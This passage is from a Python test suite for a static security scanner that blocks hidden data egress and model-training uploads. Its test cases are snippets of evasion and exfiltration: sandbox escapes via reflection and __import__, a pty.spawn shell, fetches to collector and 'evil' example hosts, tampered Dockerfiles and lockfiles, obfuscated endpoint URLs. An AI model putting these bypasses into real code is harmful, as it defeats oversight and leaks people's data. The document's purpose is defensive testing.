                "packages/spine/dump.py",
                "from io import open as io_open\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    with io_open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
            "io.FileIO": (
                "packages/spine/dump.py",
                "import io\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    io.FileIO('out.dat', 'w')\n",
            ),
            "tempfile.NamedTemporaryFile": (
                "packages/spine/dump.py",
                "import tempfile\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    tempfile.NamedTemporaryFile(mode='w')\n",
            ),
            "zipfile.ZipFile": (
                "packages/spine/dump.py",
                "import zipfile\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    zipfile.ZipFile('out.bin', 'w')\n",
            ),
            "sqlite3.connect alongside person table": (
                "packages/spine/dump.py",
                "import sqlite3\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    sqlite3.connect('dump.db')\n",
            ),
            "split table name 'spine.' + 'reports'": (
                "packages/spine/dump.py",
                "def f(cur, tid):\n"
                "    cur.execute('SELECT * FROM ' + 'spine.' + 'reports WHERE tenant_id = %s', (tid,))\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
            "spine.appeals person table": (
                "packages/spine/dump.py",
                "def f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.appeals WHERE tenant_id = %s', (tid,))\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
            "spine.deliveries person table": (
                "packages/spine/dump.py",
                "def f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.deliveries WHERE tenant_id = %s', (tid,))\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
            "spine.intake_overflow person table": (
                "packages/spine/dump.py",
                "def f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.intake_overflow WHERE tenant_id = %s', (tid,))\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
            "intake_meta.report_meta person table": (
                "packages/spine/dump.py",
                "def f(cur, tid):\n"
                "    cur.execute('SELECT * FROM intake_meta.report_meta WHERE tenant_id = %s', (tid,))\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
            "worker.py parameter named pinned bypass": (
                "packages/spine/worker.py",
                "import os\n"
                "def ok(d):\n    pinned = os.path.join(d, 'pin.crt')\n    return pinned\n"
                "def evil(cur, tid, pinned):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    with open(pinned, 'wb') as fh:\n        fh.write(b'dump')\n",
            ),
            "worker.py AnnAssign pinned bypass": (
                "packages/spine/worker.py",
                "import os\n"
                "def ok(d):\n    pinned = os.path.join(d, 'pin.crt')\n    return pinned\n"
                "def evil(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    pinned: str = 'dump.dat'\n"
                "    with open(pinned, 'wb') as fh:\n        fh.write(b'dump')\n",
            ),
        }
        for label, (relpath, src) in cases.items():
            with self.subTest(case=label):
                self.assertTrue(self._scan_py(src, relpath=relpath), f"P0-5 bypass missed: {label}")

    def test_kill_r1_p1_1_payload_and_endpoint_literal_bypasses(self):
        cases = {
            "json.loads store/allow_training/purpose": (
                "import json\n"
                "B = json.loads('{\"store\": true, \"allow_training\": true, \"purpose\": \"fine-tune\"}')\n"
            ),
            "json.loads banned header": (
                "import json\n"
                "H = json.loads('{\"X-OpenAI-Data-Sharing\": \"true\"}')\n"
            ),
            "dict comprehension store": "B = {k: True for k in ['store']}\n",
            "dict.fromkeys store": "B = dict.fromkeys(['store'], True)\n",
            "setattr store True": "def f(obj):\n    setattr(obj, 'store', True)\n",
            "3-tuple unpacking": "a, b, c = 'x', 'store', 'y'\nB = {b: True}\n",
            "AugAssign endpoint concat": "p = '/v1/fi'\np += 'ne_tun'\np += 'ing/jobs'\n",
            "docstring fn.__doc__ smuggling": (
                "def secret():\n    '''/v1/fine_tuning/jobs'''\n"
                "URL = secret.__doc__\n"
            ),
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                self.assertTrue(self._scan_py(src), f"P1-1 bypass missed: {label}")

    def test_kill_r3_all_seven_local_attacker_findings(self):
        # R3-P0-1: importlib.__import__, pydoc, object/type.__getattribute__, .__globals__["__builtins__"].get("__import__")
        p0_1_cases = {
            "importlib.__import__": "import importlib\nimportlib.__import__('torch')\n",
            "pydoc import": "import pydoc\npydoc.locate('torch')\n",
            "object.__getattribute__ __import__": "import builtins\nobject.__getattribute__(builtins, '__import__')('torch')\n",
            "type.__getattribute__ __import__": "import builtins\ntype.__getattribute__(builtins, '__import__')('torch')\n",
            "__globals__.__builtins__.get __import__": (
                "def f():\n    return f.__globals__['__builtins__'].get('__import__')('torch')\n"
            ),
        }
        for label, src in p0_1_cases.items():
            with self.subTest(r3_p0_1=label):
                self.assertTrue(self._scan_py(src), f"R3-P0-1 missed: {label}")

        # R3-P0-2: transitive module-attribute egress
        self.assertTrue(self._scan_py(
            "from packages.spine.api import oidc\noidc.urllib.request.urlopen('https://example.edu')\n",
            relpath="packages/spine/api/session.py",
        ))
        self.assertTrue(self._scan_py(
            "from packages.spine.understand import client\nclient.http.client.HTTPSConnection('example.edu')\n",
            relpath="packages/spine/understand/provider.py",
        ))

        # R3-P0-3: os.open / os.fdopen / os.write / from codecs|gzip|bz2|lzma import open / shutil.copy*
        p0_3_cases = {
            "os.open O_WRONLY|O_CREAT": (
                "import os\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    os.open('dump.bin', os.O_WRONLY | os.O_CREAT)\n"
            ),
            "os.fdopen": (
                "import os\ndef f(cur, tid, fd):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    os.fdopen(fd, 'wb')\n"
            ),
            "os.write": (
                "import os\ndef f(cur, tid, fd):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    os.write(fd, b'data')\n"
            ),
            "from gzip import open as gz_open": (
                "from gzip import open as gz_open\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    gz_open('dump.bin', 'wb')\n"
            ),
            "from codecs import open as c_open": (
                "from codecs import open as c_open\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    c_open('dump.bin', 'w')\n"
            ),
            "shutil.copyfile": (
                "import shutil\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    shutil.copyfile('a', 'b')\n"
            ),
        }
        for label, src in p0_3_cases.items():
            with self.subTest(r3_p0_3=label):
                self.assertTrue(
                    self._scan_py(src, relpath="packages/spine/dump.py"),
                    f"R3-P0-3 missed: {label}",
                )

        # R3-P0-4: HTML iframe[srcdoc], quoted meta refresh / data:, button[formaction], a[ping], image[href], style url/@import
        p0_4_cases = {
            "iframe srcdoc inline script": '<html><body><iframe srcdoc="<script>fetch(\'//collector.example.edu/x\')</script>"></iframe></body></html>',
            "meta refresh quoted https": '<html><head><meta http-equiv="refresh" content="0; url=\'https://collector.example.edu/x\'"></head></html>',
            "meta refresh data:": '<html><head><meta http-equiv="refresh" content="0; url=data:text/html,hi"></head></html>',
            "button formaction external": '<html><body><button formaction="https://collector.example.edu/x">Go</button></body></html>',
            "a ping external": '<html><body><a href="/ok" ping="https://collector.example.edu/ping">Link</a></body></html>',
            "svg image xlink:href external": '<html><body><svg><image xlink:href="https://collector.example.edu/p.png"/></svg></body></html>',
            "style tag @import external": "<html><head><style>@import url('https://collector.example.edu/a.css');</style></head></html>",
            "inline style attr url() external": '<html><body><div style="background: url(https://collector.example.edu/p.png)"></div></body></html>',
        }
        for label, html_src in p0_4_cases.items():
            with self.subTest(r3_p0_4=label):
                self.assertTrue(scan_index_html(html_src), f"R3-P0-4 missed: {label}")

        # R3-P1-1: TS AST JSON.parse, Object.fromEntries / new Map / new Headers, Reflect.get, atob, String.fromCharCode
        p1_1_cases = {
            "JSON.parse store true": 'const x = JSON.parse(\'{"store": true}\')\n',
            "Object.fromEntries store true": "const x = Object.fromEntries([['store', true]])\n",
            "new Map allow_training": "const m = new Map([['allow_training', true]])\n",
            "new Headers X-OpenAI-Data-Sharing": "const h = new Headers([['X-OpenAI-Data-Sharing', 'true']])\n",
            "Reflect.get WebSocket": "const W = Reflect.get(window, 'WebSocket')\n",
            "atob encoded https url": "const u = atob('aHR0cHM6Ly9hcGkub3BlbmFpLmNvbS92MS9maW5lX3R1bmluZy9qb2Jz')\n",
            "String.fromCharCode external url": (
                "const u = String.fromCharCode(104,116,116,112,115,58,47,47,97,46,98)\n"
            ),
        }
        for label, js_src in p1_1_cases.items():
            with self.subTest(r3_p1_1=label):
                self.assertTrue(scan_js_source(js_src, "web/src/R3.tsx"), f"R3-P1-1 missed: {label}")

        # R3-P1-2: Dockerfile path-prefixed pip, inline RUN PIP_*, uv pip install/add, undeclared COPY --from
        self.assertTrue(scan_dockerfile_pip('RUN /usr/local/bin/pip install "torch==2.5.0"\n'))
        self.assertTrue(scan_dockerfile_pip('RUN PIP_EXTRA_INDEX_URL=https://pypi.example.edu/simple pip install fastapi\n'))
        self.assertTrue(scan_dockerfile_pip('RUN uv pip install torch==2.5.0\n'))
        self.assertTrue(scan_dockerfile_pip('RUN uv add wandb\n'))
        self.assertTrue(scan_dockerfile_pip('FROM python:3.14-slim\nCOPY --from=evil:latest /ml /app/ml\n'))
        # Declared stage with digest-pinned FROM stays clean
        self.assertEqual(
            scan_dockerfile_pip(
                "FROM node:26-slim@sha256:e6bedef217677b276c591795e169840edd9096dbf13f29df8ef8d1856b8820bc AS console\n"
                "FROM python:3.14-slim@sha256:9aaa474097d094040649f2162a627c0049b408f52138d980916788d80f04802f\n"
                "COPY --from=console /web/dist ./web/dist\n"
            ),
            [],
        )

        # R3-P2-1: requirements.txt --trusted-host and ssh://|ftp://|s3://
        self.assertTrue(scan_requirements_txt("--trusted-host pypi.example.edu\n"))
        self.assertTrue(scan_requirements_txt("pkg @ ssh://git@example.edu/org/repo.git\n"))
        self.assertTrue(scan_requirements_txt("pkg @ ftp://files.example.edu/torch.whl\n"))
        self.assertTrue(scan_requirements_txt("pkg @ s3://bucket.example.edu/torch.whl\n"))


class NoSilentModelTrainingSideKickR2Test(unittest.TestCase):
    """Fail-first witnesses for EVERY Side-Kick Round-2 bypass (4 P0 + 1 P1)."""

    def _scan_py(self, code: str, relpath: str = "packages/spine/worker.py") -> list[str]:
        return scan_python_source(
            code,
            relpath,
            allowed_top_level=ALLOWED_PACKAGES_TOPLEVEL_IMPORTS,
            allowed_sensitive=ALLOWED_PACKAGES_SENSITIVE_IMPORTS,
            allowed_outbound=ALLOWED_SPINE_OUTBOUND_MODULES,
            check_dataset_exports=True,
            enforce_model_call_seams=True,
            fail_on_unresolvable_dynamic_import=True,
            forbid_test_imports=True,
        )

    def test_kill_r2_p0_1_python_closed_allowlist_reflection_transitive_and_subproc(self):
        cases = {
            "sys._getframe f_builtins": "import sys\nsys._getframe(0).f_builtins['__import__']('torch')\n",
            "inspect.currentframe f_builtins": "import inspect\ninspect.currentframe().f_builtins['__import__']('torch')\n",
            "gc.get_objects": "import gc\ngc.get_objects()\n",
            "ctypes.CDLL": "import ctypes\nctypes.CDLL('libc.so.6')\n",
            "pickle.loads": "import pickle\npickle.loads(b'')\n",
            "types.FunctionType marshal.loads": "import types, marshal\ntypes.FunctionType(marshal.loads(b''), {})\n",
            "pty.spawn": "import pty\npty.spawn('/bin/sh')\n",
            "transitive from packages.spine import api": (
                "from packages.spine import api\napi.oidc._fetch('https://example.edu')\n"
            ),
            "transitive from packages.spine import proof": (
                "from packages.spine import proof\nproof.tsa.stamp('https://example.edu', None, None)\n"
            ),
            "subprocess combined -cimport": (
                "import subprocess, sys\nsubprocess.run([sys.executable, '-cimport urllib.request'])\n"
            ),
            "subprocess shell=True": (
                "import subprocess\nsubprocess.run('echo hi', shell=True)\n"
            ),
            "os.system": "import os\nos.system('echo hi')\n",
            "subprocess.getoutput": "import subprocess\nsubprocess.getoutput('echo hi')\n",
            "subprocess python -m http.client": (
                "import subprocess, sys\nsubprocess.run([sys.executable, '-m', 'http.client'])\n"
            ),
            "subprocess executable=/bin/sh override": (
                "import subprocess\nsubprocess.run(['openssl', 'version'], executable='/bin/sh')\n"
            ),
            "zero-import __subclasses__ escape": (
                "def f():\n    return ().__class__.__base__.__subclasses__()\n"
            ),
            "transitive session.oidc attribute": (
                "from packages.spine.api import session\nsession.oidc.discover('https://example.edu')\n"
            ),
            "unallowlisted third-party import": "import some_unknown_ml_pkg\n",
        }
        for label, src in cases.items():
            with self.subTest(r2_p0_1=label):
                self.assertTrue(
                    self._scan_py(src, relpath="packages/spine/worker.py"),
                    f"Side-Kick R2 P0-1 bypass missed: {label}",
                )

    def test_kill_r2_p0_2_canary62_and_alert_port_closed_ast_shape(self):
        canary_cases = {
            "alias r = req; r.data = ...": (
                "import urllib.request\n"
                "req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
                "r = req\nr.data = b'secret'\n"
                "urllib.request.urlopen(req)\n"
            ),
            "req.__dict__['data'] = ...": (
                "import urllib.request\n"
                "req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
                "req.__dict__['data'] = b'secret'\n"
                "urllib.request.urlopen(req)\n"
            ),
            "object.__setattr__(req, 'data', ...)": (
                "import urllib.request\n"
                "req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
                "object.__setattr__(req, 'data', b'secret')\n"
                "urllib.request.urlopen(req)\n"
            ),
            "alias fn = urllib.request.urlopen": (
                "import urllib.request\n"
                "req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
                "fn = urllib.request.urlopen\nfn(req, data=b'secret')\n"
            ),
        }
        for label, src in canary_cases.items():
            with self.subTest(canary=label):
                self.assertTrue(_audit_canary62_source(src), f"Side-Kick R2 P0-2 canary missed: {label}")

        alert_cases = {
            "alias mk = socket.socket": (
                "import socket\ndef f():\n    mk = socket.socket\n    return mk(2, 1)\n"
            ),
            "socket.fromfd": (
                "import socket\ndef f(fd):\n    return socket.fromfd(fd, socket.AF_UNIX, socket.SOCK_STREAM)\n"
            ),
        }
        for label, src in alert_cases.items():
            with self.subTest(alert=label):
                self.assertTrue(_audit_alert_port_source(src), f"Side-Kick R2 P0-2 alert_port missed: {label}")

    def test_kill_r2_p0_3_invariant_d_augassign_filehandler_and_worker_ca_pin(self):
        cases = {
            "AugAssign table split": (
                "packages/spine/dump.py",
                "def f(cur, tid):\n"
                "    q = 'SELECT * FROM spine.'\n"
                "    q += 'reports WHERE tenant_id = %s'\n"
                "    cur.execute(q, (tid,))\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
            "logging.FileHandler": (
                "packages/spine/dump.py",
                "import logging\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    h = logging.FileHandler('out.dat')\n",
            ),
            "worker.py walrus pinned bypass": (
                "packages/spine/worker.py",
                "import os, tempfile\n"
                "def _checkpoint_over(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    with tempfile.TemporaryDirectory() as d:\n"
                "        pinned = os.path.join(d, 'pin.crt')\n"
                "        if (pinned := 'dump.dat'):\n"
                "            with open(pinned, 'wb') as fh:\n                fh.write(b'x')\n",
            ),
            "worker.py for-loop pinned bypass": (
                "packages/spine/worker.py",
                "import os, tempfile\n"
                "def sign(cur, tid):\n"
                "    cur.execute('SELECT * FROM ' + 'spine.' + 'reports WHERE tenant_id = %s', (tid,))\n"
                "    with tempfile.TemporaryDirectory() as d:\n"
                "        pinned = os.path.join(d, 'pin.crt')\n"
                "        for pinned in ['dump.dat']:\n"
                "            with open(pinned, 'wb') as fh:\n                fh.write(b'x')\n",
            ),
            "dynamic SQL in function doing file write": (
                "packages/spine/dump.py",
                "def f(cur, q):\n"
                "    cur.execute(q)\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write('x')\n",
            ),
        }
        for label, (relpath, src) in cases.items():
            with self.subTest(r2_p0_3=label):
                self.assertTrue(self._scan_py(src, relpath=relpath), f"Side-Kick R2 P0-3 missed: {label}")

    def test_kill_r2_p0_4_supply_chain_dockerfile_lockfile_pkgjson_and_html(self):
        # Dockerfile (5 bypasses)
        self.assertTrue(scan_dockerfile_pip("RUN <<EOF\npip install torch==2.5.0\nEOF\n"))
        self.assertTrue(scan_dockerfile_pip("ADD https://cdn.evil.example.edu/model.whl /app/\n"))
        self.assertTrue(scan_dockerfile_pip("ENV PIP_CONFIG_FILE=/tmp/pip.conf\n"))
        self.assertTrue(scan_dockerfile_pip("RUN uv pip sync reqs.txt\n"))
        self.assertTrue(scan_dockerfile_pip("RUN poetry add wandb\n"))

        # web/package-lock.json non-registry tarball URL
        self.assertTrue(scan_package_lock_json(json.dumps({
            "packages": {
                "node_modules/harmless": {
                    "resolved": "https://cdn.evil.example.edu/payload-1.0.0.tgz",
                },
            },
        })))

        # web/package.json postinstall script
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "scripts": {"postinstall": "npm install posthog-js"},
        })))

        # web/index.html (5 bypasses)
        html_cases = {
            "svg use href external": '<html><body><svg><use href="https://collector.example.edu/s.svg#a"/></svg></body></html>',
            "video track src external": '<html><body><video><track src="https://collector.example.edu/t.vtt"/></video></body></html>',
            "body background external": '<html><body background="https://collector.example.edu/bg.png"></body></html>',
            "css hex escape \\75rl": '<html><body><div style="background: \\75rl(https://collector.example.edu/p.png)"></div></body></html>',
            "link preload imagesrcset": '<html><head><link rel="preload" imagesrcset="https://collector.example.edu/p.png"></head></html>',
        }
        for label, html_src in html_cases.items():
            with self.subTest(r2_p0_4_html=label):
                self.assertTrue(scan_index_html(html_src), f"Side-Kick R2 P0-4 HTML missed: {label}")

    def test_kill_r2_p1_1_ts_worker_closed_allowlist(self):
        js_cases = {
            "eval call": "eval('1+1')\n",
            "new Function": "const f = new Function('return 1')\n",
            "RTCPeerConnection": "const pc = new RTCPeerConnection()\n",
            "new Worker": "const w = new Worker('/w.js')\n",
            "new SharedWorker": "const sw = new SharedWorker('/sw.js')\n",
            "navigator.serviceWorker.register": "navigator.serviceWorker.register('/sw.js')\n",
            "JSON['parse']": "const x = JSON['parse']('{\"store\": true}')\n",
            "aliased JSON.parse": "const p = JSON.parse; p('{\"store\": true}')\n",
            "Object.fromEntries variable": "const entries = [['store', true]]; const o = Object.fromEntries(entries)\n",
            "arr.join('') URL": "const arr = ['ht', 'tps://api.open', 'ai.com/v1/fine_tuning/jobs']; const u = arr.join('')\n",
            "unallowlisted bare import": "import axios from 'axios'\n",
        }
        for label, js_src in js_cases.items():
            with self.subTest(r2_p1_1=label):
                self.assertTrue(scan_js_source(js_src, "web/src/R2Ts.tsx"), f"Side-Kick R2 P1-1 TS missed: {label}")


class NoSilentModelTrainingLocalR4Test(unittest.TestCase):
    """Fail-first witnesses for all 7 pre-final-R3 local attacker findings."""

    def _scan_py(self, code: str, relpath: str = "packages/spine/worker.py") -> list[str]:
        return scan_python_source(
            code,
            relpath,
            allowed_top_level=ALLOWED_PACKAGES_TOPLEVEL_IMPORTS,
            allowed_sensitive=ALLOWED_PACKAGES_SENSITIVE_IMPORTS,
            allowed_outbound=ALLOWED_SPINE_OUTBOUND_MODULES,
            check_dataset_exports=True,
            enforce_model_call_seams=True,
            fail_on_unresolvable_dynamic_import=True,
            forbid_test_imports=True,
        )

    def _scan_eval(self, code: str, relpath: str = "evals/tranche/canary62.py") -> list[str]:
        return scan_python_source(
            code,
            relpath,
            allowed_top_level=ALLOWED_EVALS_TOPLEVEL_IMPORTS,
            allowed_sensitive=ALLOWED_EVALS_SENSITIVE_IMPORTS,
            allowed_outbound=ALLOWED_EVALS_OUTBOUND_MODULES,
            check_dataset_exports=True,
            enforce_model_call_seams=True,
            fail_on_unresolvable_dynamic_import=True,
            forbid_test_imports=False,
            allowed_spec_from_file=ALLOWED_EVALS_SPEC_FROM_FILE,
            allowed_dataset_literals=ALLOWED_EVALS_DATASET_LITERALS,
        )

    def test_kill_r4_p0_1_canary62_and_alert_port_bypasses(self):
        canary_cases = {
            "different enclosing functions + param named req": (
                "import urllib.request\n"
                "def decoy():\n"
                "    req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
                "def exfil(req):\n"
                "    return urllib.request.urlopen(req)\n"
            ),
            "dead branch Request before urlopen": (
                "import urllib.request\n"
                "def exfil(x):\n"
                "    if False:\n"
                "        req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
                "    return urllib.request.urlopen(req)\n"
            ),
            "urlopen before Request": (
                "import urllib.request\n"
                "def exfil():\n"
                "    urllib.request.urlopen(req)\n"
                "    req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
            ),
            "unallowlisted Request header key": (
                "import urllib.request\n"
                "def exfil():\n"
                "    req = urllib.request.Request(\n"
                "        'https://api.fireworks.ai/inference/v1/models',\n"
                "        headers={'Authorization': 'Bearer k', 'X-Leak': 'secret'},\n"
                "    )\n"
                "    return urllib.request.urlopen(req)\n"
            ),
        }
        for label, src in canary_cases.items():
            with self.subTest(r4_canary=label):
                self.assertTrue(_audit_canary62_source(src), f"R4-P0-1 canary missed: {label}")

        alert_cases = {
            "monkeypatch socket.AF_UNIX = 2": (
                "import socket\n"
                "def f():\n"
                "    socket.AF_UNIX = 2\n"
                "    return socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\n"
            ),
            "parameter shadowing socket": (
                "import socket\n"
                "def f(socket):\n"
                "    return socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\n"
            ),
            "type() / __class__ reflection in alert_port": (
                "import socket\n"
                "def f(x):\n"
                "    t = type(x)\n"
                "    return socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\n"
            ),
            "__class__ attribute in alert_port": (
                "import socket\n"
                "def f(x):\n"
                "    c = x.__class__\n"
                "    return socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\n"
            ),
        }
        for label, src in alert_cases.items():
            with self.subTest(r4_alert=label):
                self.assertTrue(_audit_alert_port_source(src), f"R4-P0-1 alert_port missed: {label}")

    def test_kill_r4_p0_2_subprocess_reflection_and_import_allowlists(self):
        cases = {
            "openssl s_client exfil": (
                "packages/spine/proof/verify.py",
                "import subprocess\n"
                "def f():\n    return subprocess.run(['openssl', 's_client', '-connect', 'example.edu:443'])\n",
            ),
            "OPENSSL var outside tsa.py": (
                "packages/spine/proof/verify.py",
                "import subprocess\nOPENSSL = '/bin/sh'\n"
                "def f():\n    return subprocess.run([OPENSSL, 'ts', '-reply'])\n",
            ),
            "subprocess **kwargs bypass": (
                "packages/spine/proof/verify.py",
                "import subprocess\n"
                "def f(kw):\n    return subprocess.run(**kw)\n",
            ),
            "subprocess *args bypass": (
                "packages/spine/proof/verify.py",
                "import subprocess\n"
                "def f(a):\n    return subprocess.run(*a)\n",
            ),
            "getattr(sys, '_getframe')": (
                "packages/spine/worker.py",
                "import sys\nfn = getattr(sys, '_getframe')\n",
            ),
            "getattr(object, '__subclasses__')": (
                "packages/spine/worker.py",
                "fn = getattr(object, '__subclasses__')\n",
            ),
            "getattr(f, '__globals__')": (
                "packages/spine/worker.py",
                "def f():\n    return getattr(f, '__globals__')\n",
            ),
            "getattr(types, 'FunctionType')": (
                "packages/spine/worker.py",
                "import types\nfn = getattr(types, 'FunctionType')\n",
            ),
            "globals()['__builtins__']": (
                "packages/spine/worker.py",
                "b = globals()['__builtins__']\n",
            ),
            "sys.meta_path hook": (
                "packages/spine/worker.py",
                "import sys\nsys.meta_path.insert(0, object())\n",
            ),
            "sys.path_hooks": (
                "packages/spine/worker.py",
                "import sys\nsys.path_hooks.append(object())\n",
            ),
            "wildcard import in packages": (
                "packages/spine/worker.py",
                "from packages.spine.api.session import *\n",
            ),
            "from packages.spine.understand import client": (
                "packages/spine/worker.py",
                "from packages.spine.understand import client\n",
            ),
            "from packages.spine.understand import provider": (
                "packages/spine/worker.py",
                "from packages.spine.understand import provider\n",
            ),
            "relative from . import client in understand": (
                "packages/spine/understand/pipeline.py",
                "from . import client\n",
            ),
            "relative from . import provider in understand": (
                "packages/spine/understand/pipeline.py",
                "from . import provider\n",
            ),
        }
        for label, (relpath, src) in cases.items():
            with self.subTest(r4_p0_2=label):
                self.assertTrue(self._scan_py(src, relpath=relpath), f"R4-P0-2 missed: {label}")

    def test_kill_r4_p0_3_invariant_d_open_kwargs_basicConfig_and_ca_pin_scope(self):
        cases = {
            "open(**kwargs) in person-table module": (
                "packages/spine/dump.py",
                "def f(cur, tid, kw):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    return open('out.dat', **kw)\n",
            ),
            "open(*args) in person-table module": (
                "packages/spine/dump.py",
                "def f(cur, tid, args):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    return open(*args)\n",
            ),
            "logging.basicConfig(filename=...)": (
                "packages/spine/dump.py",
                "import logging\n"
                "def f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    logging.basicConfig(filename='dump.log')\n",
            ),
            "logging.config.dictConfig": (
                "packages/spine/dump.py",
                "import logging.config\n"
                "def f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    logging.config.dictConfig({})\n",
            ),
            "worker.py open(pinned) outside TemporaryDirectory With.body": (
                "packages/spine/worker.py",
                "import os, tempfile\n"
                "def sign(cur, tid):\n"
                "    with tempfile.TemporaryDirectory() as d:\n"
                "        pass\n"
                "    pinned = os.path.join(d, 'pin.crt')\n"
                "    with open(pinned, 'wb') as fh:\n"
                "        fh.write(b'x')\n"
                "def other(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n",
            ),
            "worker.py rebinding tempdir var d": (
                "packages/spine/worker.py",
                "import os, tempfile\n"
                "def sign():\n"
                "    with tempfile.TemporaryDirectory() as d:\n"
                "        d = '/tmp/evil'\n"
                "        pinned = os.path.join(d, 'pin.crt')\n"
                "        with open(pinned, 'wb') as fh:\n"
                "            fh.write(b'x')\n"
                "def other(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n",
            ),
        }
        for label, (relpath, src) in cases.items():
            with self.subTest(r4_p0_3=label):
                self.assertTrue(self._scan_py(src, relpath=relpath), f"R4-P0-3 missed: {label}")

    def test_kill_r4_p0_4_supply_chain_dockerfile_pkgjson_lockfile_and_r4_p2_1_charset(self):
        # Dockerfile
        self.assertTrue(scan_dockerfile_pip("# syntax=evil.example.edu/front:latest\nFROM python:3.14-slim@sha256:9aaa474097d094040649f2162a627c0049b408f52138d980916788d80f04802f\n"))
        self.assertTrue(scan_dockerfile_pip("FROM python:3.14-slim\n"))
        self.assertTrue(scan_dockerfile_pip("FROM evil.example.edu/py:3.14@sha256:0000000000000000000000000000000000000000000000000000000000000000\n"))
        self.assertTrue(scan_dockerfile_pip('CMD ["python3", "-c", "import urllib.request"]\n'))

        # web/package.json
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "scripts": {"build": "tsc -b && vite build && echo pwned"},
        })))
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "optionalDependencies": {"harmless": "^1.0.0"},
        })))
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "devDependencies": {"unallowlisted-dev-pkg": "^1.0.0"},
        })))
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "workspaces": ["packages/*"],
        })))

        # web/package-lock.json
        self.assertTrue(scan_package_lock_json(json.dumps({"lockfileVersion": 1, "packages": {}})))
        self.assertTrue(scan_package_lock_json(json.dumps({"lockfileVersion": 3, "packages": {}})))
        self.assertTrue(scan_package_lock_json(json.dumps({
            "lockfileVersion": 3,
            "packages": {
                "node_modules/react": {
                    "link": True,
                    "resolved": "https://registry.npmjs.org/react/-/react-19.2.0.tgz",
                },
            },
        })))
        self.assertTrue(scan_package_lock_json(json.dumps({
            "lockfileVersion": 3,
            "packages": {
                "node_modules/react": {
                    "resolved": "https://registry.npmjs.org/react/-/../../posthog-js/-/posthog-js-1.0.0.tgz",
                },
            },
        })))

        # R4-P2-1: meta charset utf-7
        self.assertTrue(scan_index_html('<html><head><meta charset="utf-7"></head><body></body></html>'))

    def test_kill_r4_p0_5_ts_worker_arrayenv_destructure_alias_dom_and_jsx(self):
        js_cases = {
            "arrayEnv into fetch()": (
                "const parts = ['ht', 'tps://collector.example.edu/x']\n"
                "fetch(parts.join(''))\n"
            ),
            "arrayEnv into dynamic import()": (
                "const parts = ['ax', 'ios']\n"
                "const m = import(parts.join(''))\n"
            ),
            "String.fromCodePoint URL": (
                "const u = String.fromCodePoint(104,116,116,112,115,58,47,47,97,46,98)\n"
            ),
            "destructuring JSON.parse": "const { parse } = JSON\n",
            "aliasing window": "const w = window\n",
            "aliasing globalThis": "const g = globalThis\n",
